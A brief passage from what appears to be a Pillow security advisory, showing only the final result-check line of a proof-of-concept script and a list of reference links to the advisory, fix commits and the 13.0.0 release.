print("BUG" if control_clean and (leaked or crashed) else "OK")
```
</details>

## References

- WEB: <https://github.com/python-pillow/Pillow/security/advisories/GHSA-xcvg-w56q-r89m>
- WEB: <https://github.com/python-pillow/Pillow/commit/53318b50e8e9e85a57d033d4d879e1398d97aeb1>
- WEB: <https://github.com/python-pillow/Pillow/commit/ec5f1cbcf67275641abaad5c065ffb64a0a804a9>
- PACKAGE: <https://github.com/python-pillow/Pillow>
- WEB: <https://github.com/python-pillow/Pillow/releases/tag/13.0.0>
